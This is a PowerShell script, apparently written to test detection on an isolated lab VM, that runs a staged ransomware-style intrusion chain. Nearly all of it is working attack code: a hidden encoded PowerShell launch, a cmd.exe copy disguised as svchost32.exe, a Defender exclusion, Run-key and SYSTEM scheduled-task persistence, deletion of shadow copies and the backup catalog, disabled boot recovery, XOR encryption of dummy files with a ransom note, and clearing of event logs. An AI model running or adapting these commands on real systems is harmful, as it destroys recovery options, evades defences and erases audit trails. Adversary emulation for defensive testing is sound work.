# Scripted multi-stage intrusion chains (not Atomic Red Team), run on the isolated lab VM.
# One chain per file, so that a Defender block of one chain does not stop the others. Each chain mimics an intrusion seen in public reports: stages run minutes apart, traces are left in place.
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$w = 'C:\Users\Public\Libraries\upd'; New-Item -ItemType Directory -Force $w | Out-Null
function Stage($n, [scriptblock]$b) { Write-Output "stage: $n"; try { & $b 2>&1 | Out-Null } catch { Write-Output "  error: $($_.Exception.Message)" }; Start-Sleep -Seconds (Get-Random -Min 20 -Max 50) }
function Enc($s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

  Stage 'initial execution: office-style child process chain' { Start-Process cmd.exe ("/c powershell -nop -w hidden -enc " + (Enc 'whoami /all > C:\Users\Public\Libraries\upd\id.txt')) -Wait }
  Stage 'stage payload' { Copy-Item "$env:SystemRoot\System32\cmd.exe" "$w\svchost32.exe"; Set-Content "$w\run.ps1" 'Get-ChildItem C:\Users -Recurse -Include *.docx,*.xlsx,*.pdf -EA 0 | Select -First 50' }
  Stage 'defence evasion' { Add-MpPreference -ExclusionPath $w }
  Stage 'persistence' { reg add 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run' /v Updater /t REG_SZ /d "$w\svchost32.exe" /f; schtasks /create /tn 'OneDrive Sync Check' /tr "powershell -w hidden -ep bypass -File $w\run.ps1" /sc onlogon /ru SYSTEM /f }
  Stage 'inhibit recovery' { vssadmin delete shadows /all /quiet; bcdedit /set '{default}' recoveryenabled No; bcdedit /set '{default}' bootstatuspolicy ignoreallfailures; wbadmin delete catalog -quiet }
  Stage 'encrypt files' { $d='C:\Users\Public\Documents\victim'; New-Item -ItemType Directory -Force $d|Out-Null; 1..400|%{ Set-Content "$d\f$_.docx" ('x'*2048) }; Get-ChildItem $d | %{ $b=[IO.File]::ReadAllBytes($_.FullName); [IO.File]::WriteAllBytes($_.FullName+'.locked',($b|%{$_ -bxor 0x5a})); Remove-Item $_.FullName }; Set-Content "$d\README_RESTORE.txt" 'Your files are encrypted' }
  Stage 'clear logs' { wevtutil cl Security; wevtutil cl 'Windows PowerShell'; wevtutil cl Application }
Write-Output 'done'
